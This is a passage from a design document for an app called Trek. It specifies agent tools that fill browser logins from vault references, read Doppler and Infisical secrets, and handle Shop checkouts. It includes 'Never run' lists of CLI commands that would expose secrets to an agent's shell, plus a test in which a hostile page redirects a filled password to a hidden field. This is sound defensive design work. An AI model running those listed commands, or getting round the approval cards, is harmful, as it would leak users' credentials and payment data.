`secret list` whose values must never appear in Trek's output.

#### Browser login fills (`browser_fill_secret`, `vault://`)

The user's own fill path is in `panels/browser/passwords.rs` on main:
- `passwords.js` runs in the `TrekPasswords` world, top frame only, and messages from frames are
  dropped;
- `fill(wv, origin, username, password)` passes the values as `callAsyncJavaScript` arguments;
- `vault::fills` is the origin rule;
- `TabPasswords.filled` and `scripted` track the page;
- `password_redact` keeps filled values out of agent tool results;
- `password_agent_script` makes Trek fill only after a reload once an agent has run a script.

The agent's fill reuses each of these.

- **The tool.** `browser_fill_secret {ref, reference, field: "password"|"username"|"otp"}` joins
  the Browser's agent tools (`agent.rs`).
  - `reference` is `vault://<origin>/<username>` (a login in Trek's vault, imported ones
    included), `op://…` (with `?attribute=otp` for a code) or `keychain://…`.
  - The field must be the kind named. `passwords.js` checks the element's type and autocomplete
    in Trek's own world, since a page could move a ref's attribute to a field that sends its
    value elsewhere.
- **The card (`secret_use.rs`, a new `Mode::Fill`).**
  - It shows the reference, the page's origin as WebKit reports it, the field kind, and "Trek
    fills this page itself, never a frame inside it".
  - Grants for fills name origins: Phase 1's `Grant` hosts field, read as origins in fill mode.
  - A `vault://` fill also asks for Touch ID, as the user's own fill does, so an agent can't fill
    a login the user couldn't fill without it. 1Password asks in its own way.
- **Resolving.**
  - `vault://` needs `Vault::find(origin, username)`, a small addition to `vault.rs` next to
    `for_page`. `vault::fills(saved, page)` must hold.
  - `op://` and `keychain://` use Phase 1's `providers::fetch`. The fill is refused unless the
    page's origin is one the grant names.
- **What the agent sees after.** `browser_snapshot` shows the field as
  `[filled from vault://github.com/alice]`. `browser_eval` and `browser_screenshot` ask every
  time while the page holds the value, with no "for this session".
- **Platforms.** macOS only, until the Browser has its script world on WebView2 and WebKitGTK
  (ledger `browser-passwords`). The tool is not offered elsewhere.
- **Fixture.** It extends `fixtures/passwords_check.py`:
  - a top page with a login form and an iframe that also has a password field;
  - fills go to the top page only;
  - a page that moves the ref to a hidden field gets nothing;
  - a page at another origin gets nothing;
  - a scripted page needs a reload;
  - the snapshot shows the reference, never the value.

  Use `Vault::temp_vault` for the store.
- **Open risk.** A login form inside a cross-origin frame (some single sign-on pages) can't be
  filled. That's deliberate, and the tool says why.

### Phase 4: Doppler, Infisical, Shop step 2

#### Doppler (`doppler://<project>/<config>/<NAME>`)

**Authentication.** A **service token** (`dp.st.<config>.…`) is read-only and scoped to one
config. It's kept in the Keychain as `provider-token:doppler:<project>/<config>` (one per config),
and checked with `doppler me --json`. A service-account token (`dp.sa.…`) is accepted too.
Personal CLI tokens (`dp.pt.…`) are refused, since one reaches every project the person can.

**Commands.** Each runs with `DOPPLER_TOKEN` in the environment, `DOPPLER_CONFIG_DIR` set to a
private folder (so the user's `~/.doppler/.doppler.yaml` and its keyring token are neither read
nor written) and `--no-check-version`:

| Step | Command | Output |
|---|---|---|
| Status | `doppler me --json` | *(docs only)* the token's name, type and workplace. A bad token gives `{"error":"Invalid Auth token"}`, exit 1 (seen) |
| Labels | `doppler secrets --only-names --json -p <project> -c <config>` | Names only: "omit all values" |
| Value | `doppler secrets get <NAME> --plain -p <project> -c <config>` | The computed value alone (references between secrets resolved). The API equivalent is `GET /v3/configs/config/secret?project&config&name` returning `{name, value: {raw, computed, note}}` |
| No token | any | `Doppler Error: you must provide a token`; with `--json`, `{"error":"you must provide a token"}`; exit 1 (seen) |

**Never run:** `doppler login` (its token goes into the login Keychain through `/usr/bin/security`,
where an agent's shell can read it), `doppler run` (it writes an encrypted fallback file by
default), `secrets download`, `--copy` (the clipboard), `secrets set`, `delete` and `upload`.

**Rate limits** (per token, 2026-10): API secret reads 120 a minute on Developer, 240 on Team and
480 on Enterprise; plain reads 240 or 480 a minute.

**Row:** Not installed · Add a service token · Connected · N configs · Doppler refused a token.
The next step is Add service token… (project and config are read from the token).

**Fixture:** a stand-in `doppler` in `TREK_SECRETS_BIN` that answers `me`, `secrets
--only-names` and `secrets get --plain`. It errors in Doppler's own JSON, and fails the test if
`login`, `run`, `download` or `--copy` is ever called. Tokens are built at run time
(`dp.st.dev.` + random).

**Install:** the release tarball for each platform against `checksums.txt`. There's a detached
`.sig` too, which Trek could check against Doppler's published key. The macOS build is signed ad
hoc only.

#### Infisical (`infisical://<project id>/<env>/<path…>/<NAME>`)

**Authentication.**
- A **machine identity with universal auth**: client id and client secret, kept in the Keychain as
  `provider-token:infisical:<identity>`.
- Trek gets a short-lived access token by running `infisical login --method universal-auth
  --plain --silent` with `INFISICAL_UNIVERSAL_AUTH_CLIENT_ID` and
  `INFISICAL_UNIVERSAL_AUTH_CLIENT_SECRET` in the environment, never on the command line.
- It keeps that token in memory until its TTL runs out (Infisical's default is 30 days; the
  identity's settings decide).
- A bad pair gives `error: unable to authenticate with universal auth … [status-code=401]
  [message="Invalid credentials"]`, exit 1 (seen).

**Commands.** Each runs with `INFISICAL_TOKEN=<access token>`, `INFISICAL_DISABLE_TELEMETRY=1`
(the CLI's telemetry is on by default), `INFISICAL_DISABLE_UPDATE_CHECK=true`, `INFISICAL_DOMAIN`
for EU (`https://eu.infisical.com/api`) or self-hosted, and a private `HOME`:

| Step | Command | Output |
|---|---|---|
| Value | `infisical secrets-manager secrets get <NAME> --projectId <id> --env <env> --path </path> --plain --silent` | The value alone (`--expand` on by default resolves references) |
| Labels | `infisical secrets-manager secrets get --projectId <id> --env <env> --path </path> -o json --silent` | An array of `{key, value, type, _id, secretPath, tags, comment, workspace, …}`. No names-only flag, so Trek reads `key`, `secretPath` and `comment` and drops `value` at once |
| No project | any | `Please either run infisical init to connect to a project or pass in project id with --projectId flag`, exit 1 (seen) |

1. **The command layout changed.** In 0.45 the commands live under `secrets-manager` (alias
   `sm`); `infisical secrets get` still works. Trek uses the long form and pins the version.
2. **`--env` defaults to `dev`.** Trek always passes it, from the reference.
3. **Never run:** `infisical run` (Trek runs commands itself), `login` without
   `--method universal-auth` (a user login goes into a profile on disk), `export`, `agent`,
   `proxy`, `agent-vault` and `scan`.
4. **Rate limits** (Infisical Cloud, per client IP a minute): secret operations 120 on Free, 300
   on Pro and 500 on Advanced and Enterprise; 600 requests a minute overall.
5. **Agent Vault** is now documented without the "preview" label. It is a proxy that attaches
   credentials at the network edge, for agents in sandboxes. It isn't used here, but it is the
   model for hosts per grant at the network layer, if Trek ever proxies.

**Row:** Not installed · Add a machine identity · Connected · domain · Infisical refused the
credentials. The next step is Add machine identity… (client id, client secret, and the domain: US,
EU or a URL).

**Fixture:** a stand-in `infisical` that answers `login --method universal-auth --plain` with a
token built at run time and answers `sm secrets get`. It fails the test if a client secret
appears in its arguments, or if `run` or `export` is called.

**Install:** the release tarball against `checksums-darwin.txt` (macOS), or `checksums.txt`
elsewhere. The macOS build is signed ad hoc only.

#### Shop step 2 (waits on decision 5)

This needs, in order:
1. A registered Shop app in Shopify's Dev Dashboard, enabled for the `personal_agent` scope and
   the `https://mcp.shop.com` resource.
2. Shopify's approval of Trek as a client for `complete_checkout`.
3. The permissions Shop grants that client for spend requests.

None of these is applied for now. Once they exist:

- **Sign-in.** The device flow with Trek's own client: `POST https://accounts.shop.app/oauth/device`
  with `client_id`, `resource=https://mcp.shop.com`, `scope=personal_agent` and a `device_name`
  of 1 to 64 characters with no hostname, then poll `/oauth/token` every `interval` seconds,
  adding 5 on `slow_down`. The token goes in the Keychain, in an `Authorization: Bearer` header
  only, and never in arguments. On `invalid_token`, stop and ask before signing in again. The
  CLI's own shape, seen here: `{signed_in: false, pending: {verification_uri, user_code,
  expires_at, interval, verification_uri_complete}, credential: {store, resource}}`.
- **`complete_checkout`** goes behind the purchase card from Phase 2:
  1. Read `get_checkout` fresh.
  2. Go on only if the status is `ready_for_complete`.
  3. Show the `checkout_summary` verbatim and the offered `payment.instruments` with **no
     default**.
  4. Touch ID or Face ID.
  5. Send once with the chosen instrument copied exactly, from memory, never from a file the
     agent can read.
  6. If the outcome is unclear, `get_checkout` and stop.
  7. `checkout_completion_ineligible` falls back to the step 1 handoff.
- **Spend requests** (stores not on Shopify):
  - `create_spend_request` takes `business`, `currency`, `totals`, `approval_limit` (Trek's card
    shows it as the ceiling), `instrument_id` from `get_account`, and `context.intent` of 100 to
    500 characters. The shopper approves at its `continue_url` in Shop.
  - `get_spend_request` without `include` is a pure read. With `include: "card"` it issues the
    card, which Trek requests once, never concurrently and never retried. In the CLI form that's
    `--output-file`, a 0600 file that refuses to overwrite.
  - The card fill is Phase 2's `browser_fill_payment`, into top-page card forms only (decision 8
    keeps processors' frames for Link-backed payments), then `complete_spend_request` reports the
    outcome.
  - Turned off by Shop, the tools answer "This operation is currently unavailable and was not
    executed. Do not retry automatically."
- **Never:** `create_spend_permission`, or `context.reviewer: "agent"` (rule 5).
- **Row:** Off · Ready (no sign-in) · Signed in · email · Waiting for you in Shop.

## Not doing

- **Reading Apple Passwords**, or other apps' Keychain items. There is no API for the first, and
  the second means a macOS prompt the user can't tell apart from an attack.
- **Becoming a credential manager.** That means no AutoFill provider extension and no Credential
  Exchange import.
- **Returning a value to an agent as a tool result.**
- **Issuing Shared Payment Tokens as a Stripe business.** That would make Trek hold users' payment
  methods.
- **Storing card data**, even encrypted.
- **Auto-approved purchases** under any threshold.
- **Posing as a partner client** of 1Password, Shopify or Stripe.

## Decisions for the owner

Answered by the owner on 2026-12-10.

1. **The order: secrets first, then Link, then Shop.** Phase 1 is the Keychain store and
   1Password, as proposed. Payments wait until it has landed.
2. **"Allow in this project" exists,** with three lengths: an hour, until Trek quits, or always.
   "Always" covers one exact reference only; a grant ending in `/*` (a whole vault or item) takes
   an hour or until Trek quits, never always.
3. **Hosts per grant: yes, as proposed.** A grant may name the hosts a secret may be sent to, and
   "Trek runs it" refuses a command under that grant that reaches any other host. Commands whose
   hosts can't be read (the shell parse finds none it trusts) ask, even under a grant.
4. **Default ask rules:** on for payment CLIs (`link-cli spend-request*`, `shop checkout
   complete*`, `shop spend-request*`) when that connection is on; offered, off by default, for
   secret CLIs (`op read`, `bw get`, `bws secret get`, `doppler secrets`, `infisical secrets`).
5. **Partner programs: not now.** Trek doesn't apply to Shopify for `complete_checkout`, register
   a Shop or Link OAuth client, or join 1Password for Agents' waitlist yet; each needs business
   details the owner hasn't set up. Shop stays at step 1 and Link uses `link-cli`'s device flow.
6. **Link outside the US and Canada: hide the row.** No "Not available in your region" line.
7. **MCP tokens stay in the shared store behind the deny rule for now.** They move to the
   build-tied store once Trek is signed with its Developer ID team, which ends the per-build
   prompt. Phase 0 builds the deny rule and the shared store's refusal of secret and provider-token
   prefixes.

Raised by the research for Phases 2 to 4, and answered by the owner on 2026-12-10:

8. **Card fills into processors' frames: Stripe, Shopify and Adyen only, and only for a
   Link-backed payment.**
   - `browser_fill_payment` may fill into a frame only when the top page is at the approved
     merchant's origin and the frame's origin, as WebKit reports it, is one of three processors'
     card-field origins:
     - Stripe's (`https://js.stripe.com`);
     - Shopify's checkout card fields;
     - Adyen's hosted fields.

     The list is exact origins in Trek's code. Shopify's and Adyen's are each read from a live
     checkout and given a test page before they're added.
   - The credential must come from an approved Link spend request: a Link virtual card, or a Link
     Pay Token (whose field is in a `js.stripe.com` frame). Nothing else is filled into a frame.
     A Shop spend request's card (step 2) fills top-page card forms only.
   - Any other processor's frame (Braintree, for one) is never filled. The tool says so, and the
     user pays on the page themselves.
9. **Shop's row has no sign-in until step 2.** Step 1 is anonymous: search, carts, checkouts and
   the handoff to the merchant's page. Trek never uses the Shop CLI's public OAuth client. A
   sign-in, with Trek's own registered client, comes only with step 2 (decision 5).
10. **Link's binary downloads only on Connect, and only where the row shows.** Nothing is
    fetched ahead of time. The pinned binary (153 MB on a Mac; npm under Trek's Node on an Intel
    Mac) downloads when the user presses Connect, with its size on the button. That button exists
    only where Link's row shows: the US or Canada, or where a Link session is already kept
    (decision 6).
